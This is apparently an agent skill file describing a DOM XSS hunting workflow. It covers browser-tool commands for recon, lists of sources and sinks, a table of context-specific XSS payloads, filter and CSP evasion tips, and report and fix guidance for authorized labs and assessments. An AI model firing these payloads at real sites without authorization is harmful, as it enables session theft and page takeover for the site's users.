---
name: dom-xss-hunting
description: Find and verify DOM-based XSS by tracing browser-side sources into dangerous sinks using bctl, selecting context-appropriate payloads, and confirming execution. Use for DOM XSS labs, security assessments, or reviewing a web app's client-side scripts.
---

# DOM XSS hunting

DOM XSS is a **source → sink** dataflow bug in client-side JavaScript. Find where
attacker-controlled browser data enters a dangerous sink, confirm the injection
context, then craft a payload that executes.

Related skills: `xss-finding`, `xss-context-payloads`, `xss-filter-evasion`,
`client-side-template-injection`, `csp-bypass`.

## 1. Collect the client-side surface

Open the target with `bctl` and dump inline + same-origin external scripts:

```bash
python3 scripts/scan_dom_xss.py --session steel --open 'https://target.example/' --out /tmp/dom-xss-recon
```

Or manually:

```bash
bctl --session steel open 'https://target.example/?q=marker'
bctl --session steel eval 'JSON.stringify(Array.from(document.scripts).map(s=>s.src||s.textContent))'
```

If the app uses SPAs, inspect loaded network JS as well (`bctl network`), and
remember lazy chunks only appear after navigation/interaction.

## 2. Identify sources and sinks

**Sources** (attacker-influenced browser data):

- `location.search`, `location.hash`, `location.href`, `location.pathname`
- `document.referrer`, `document.URL`, `document.documentURI`
- `window.name`, `document.cookie`
- `localStorage`, `sessionStorage`, `IndexedDB`, Cache API
- `postMessage` / `message` event `event.data`
- `URLSearchParams`, `decodeURIComponent`, `new URL(...)`
- Fetch/XHR/WebSocket/EventSource responses containing attacker-influenced data
- JSON/XML parsed by the page: `JSON.parse`, `Response.json()`,
  `DOMParser`, `responseXML` (user-controlled fields/properties)
- DOM clobbering: undefined globals read by the page and later fed to a sink
- HTML attributes read by scripts/selectors (`data-*`, `src`, `href`,
  `dataset`, `attr()`) and passed onward

**Request-routing sinks** (can become XSS by controlling where data is sent or
fetched): `fetch`, `XMLHttpRequest`, `WebSocket`, `EventSource`,
`navigator.sendBeacon`, and the base of `new URL(path, base)`. A URL parameter
that selects an API base or redirect target is as dangerous as an HTML sink.

**Sinks** (where data becomes HTML/JS/URL):

- HTML/JS injection: `innerHTML` (including shadow roots), `outerHTML`,
  `insertAdjacentHTML`, `document.write`, `document.writeln`,
  `createContextualFragment`, `setHTMLUnsafe`, `setAttribute('srcdoc', ...)`,
  `JSON.parse` + `eval`, `eval`, `new Function`, `setTimeout`/`setInterval`
  with a string
- jQuery: `.html()`, `.append()`, `.prepend()`, `.before()`, `.after()`,
  `.replaceWith()`, `$(userInput)`, `parseHTML`
- DOM navigation/URL sinks: `location = ...`, `location.href = ...`,
  `location.assign`, `location.replace`, `.src = ...`, `.href = ...`,
  `object.data`, `embed.src`, `base.href`
- Framework sinks: Angular `bypassSecurityTrustHtml`, React
  `dangerouslySetInnerHTML`, Vue `v-html`

Common patterns to grep for:

```bash
rg -n "innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|location\.(search|hash|href)|URLSearchParams|postMessage|localStorage" /tmp/dom-xss-recon
```

## 3. Confirm the dataflow with a marker

Add/alter one query parameter or fragment at a time with a unique marker such as
`zzx9`. Then inspect the live DOM and see exactly where the marker landed:

```bash
bctl --session steel open 'https://target.example/?param=zzx9'
bctl --session steel eval 'document.documentElement.outerHTML.includes("zzx9")'
bctl --session steel eval 'document.body.innerHTML'
```

Determine the **injection context** before choosing a payload:

- Parsed as HTML content / element body (`innerHTML`, `document.write`)?
- Inside an HTML attribute (quoted or unquoted)?
- Inside a `<select>` / `<option>` where tags are restricted?
- Inside a `<script>` string, JS expression, or JSON?
- Inside a URL (`href`/`src`) or CSS?
- Sanitized? Check which tags/attributes survive.

## 4. Choose a payload for the context

Prefer `alert(document.domain)` to prove origin execution. Other probes:
`prompt(1)`, `print()`, or a non-blocking DOM marker for noisy tests.

| Context | Payload |
|---|---|
| `innerHTML` / `insertAdjacentHTML` / jQuery `.html()` | `<img src=x onerror=alert(document.domain)>` |
| Same, when `<img>` is filtered | `<details open ontoggle=alert(document.domain)>`, `video><source onerror=...>`, or `iframe srcdoc=...` (Academy notes `svg onload` via `innerHTML` may not fire in modern browsers; test it) |
| `document.write` into normal HTML | `<img src=x onerror=alert(document.domain)>` or `<script>alert(document.domain)</script>` |
| `document.write` inside `<select>`/`<option>` | `</select><img src=x onerror=alert(document.domain)>` or `</option></select><img src=x onerror=alert(document.domain)>` |
| Quoted HTML attribute | `" autofocus onfocus=alert(document.domain) x="` or `"><img src=x onerror=alert(document.domain)>` |
| Unquoted HTML attribute | ` autofocus onfocus=alert(document.domain) ` |
| `href`/`src` URL | `javascript:alert(document.domain)` (may require a click) |
| JS string inside `<script>` | `';alert(document.domain);//` or `</script><script>alert(document.domain)</script>` |
| JSON embedded in HTML | `</script><img src=x onerror=alert(document.domain)>` |
| `postMessage` handler | `postMessage('<img src=x onerror=alert(document.domain)>','*')` from an attacker page/console |
| AngularJS expression sink | `{{constructor.constructor('alert(document.domain)')()}}` |

Context quirks:

- `<script>` inserted via `innerHTML` does **not** execute; use an event-handler
  element such as `<img onerror=...>`.
- Reflected/stored DOM XSS: the server may echo input into a JS string or DOM
  field (e.g. `eval('var data = "reflected"')` or `element.innerHTML =
  comment.author`); the client-side sink then processes server-reflected or
  stored data. Inspect both the server response and the sink.
- Inside `<select>`, the parser ignores non-option content until you close the
  element (`</select>`), so break out first.
- If a sanitizer strips one event handler or tag, try `svg/onload`,
  `details/open/ontoggle`, `video/onerror`, `body/onpageshow`, or malformed
  attribute quoting.
- If CSP blocks inline handlers, look for script gadgets, external script
  hosts, `base-uri` issues, or non-HTML sinks instead.
- `textContent`, `innerText`, and `createTextNode` are safe HTML sinks.

URL-encode the payload when putting it in a query parameter or hash so the
browser delivers the exact injected string.

## 5. Trigger and verify

Open the crafted URL (or dispatch the `postMessage`) and confirm execution:

```bash
bctl --session steel open 'https://target.example/?q=<url-encoded-payload>'
bctl --session steel console --clear
bctl --session steel eval 'document.body.innerText.includes("Congratulations, you solved the lab!")'
```

`bctl` auto-accepts dialogs, so an `alert` may only appear in `bctl console` as
a warning. For reliable automation, first test with a payload that mutates the
DOM (for example `onerror=document.body.dataset.x=1`) then replace it with the
required `alert(document.domain)`.

For labs, verify the header says **Solved** / the congratulations text is shown.
For real targets, collect evidence: source line, sink line, exact request,
payload, and a screenshot or console/DOM proof.

## 6. Modern DOM gadgets and DOM Invader v3

Modern apps expose more sources/sinks than simple `innerHTML`. Check for:

- **DOM clobbering**: page reads an undefined global or DOM property; inject
  named elements (`<img name=getElementById>`, `<form name=querySelector>`) or
  same-id/name anchors to shadow it. Then use the clobbered value in a sink
  (`script.src`, `innerHTML`, etc.). See `csp-bypass` for the CSP-bypass version.
- **Prototype pollution**: query/hash/JSON input pollutes `Object.prototype`,
  then a gadget property reaches a sink. Test with templates like
  `?__proto__[x]=value` or JSON `{"__proto__":{"x":"value"}}`.
- **HTML attribute gadgets**: scripts read `dataset.*`, `attr('data-*')`, or
  query selectors like `[data-src]` and pass them to `innerHTML`, `script.src`,
  `eval`, or jQuery. If sanitized HTML keeps `data-*` attributes (DOMPurify
  often does), these become script gadgets — inject the right element/classes.
- **JSON/XML property flows**: API response fields rendered via `innerHTML` or
  used in URLs. Put the canary at both start and end of a property value (a URL
  sink only matters if you control the start).
- **Newer sinks** instrumented by DOM Invader v3: `setHTMLUnsafe` on elements and
  shadow roots, a shadow root's own `innerHTML`, `srcdoc` via `setAttribute`,
  `object.data`, `embed.src`, `base.href`.
- **Defenses**: check CSP and Trusted Types effect on the sink. `eval` without
  `unsafe-eval`, inline handlers under CSP, or Trusted Types can block a finding;
  look for gadgets/dangling markup instead (see `csp-bypass`).

DOM Invader v3 (Burp 2026.12.2) automates much of this: inject a canary, see
sources reaching sinks, scan URL/hash parameters (including ones the page asks
`URLSearchParams` for), follow the canary with `'"<>\` to see encoding/removal,
find DOM-clobbering/prototype-pollution/HTML-attribute gadgets, record JSON/XML
reads, and confirm/exploit findings in a background tab. It can also be driven
by the Burp AT command API. If you cannot use it, emulate: browse with canaries,
diff the DOM, and inspect script source.

## 7. Report

State:

1. **Source** — parameter/hash/property and how it reaches the script.
2. **Sink** — function/DOM assignment and why it is dangerous.
3. **Payload** — exact encoded URL or message.
4. **Impact** — same-origin JS execution, session/token theft, CSRF-like
   actions, defacement, etc.
5. **Fix** — use safe DOM APIs (`textContent`, `createElement`), context-aware
   encoding, allowlist sanitization (e.g. DOMPurify), validate URLs, and avoid
   `eval`/`document.write` with untrusted input.

## Notes

- Treat the target as authorized scope only.
- All browser HTTP goes through `bctl`; do not use `curl`, `wget`, or direct
  `requests`/`fetch` clients outside the page.
- `bctl` stores its per-session state under `./.bctl` in the current working
  directory. Run the scanner and all `bctl` commands from the same directory, or
  reattach the session in the directory where you run the scan.
- Keep target outputs in a work directory, not inside this skill directory.
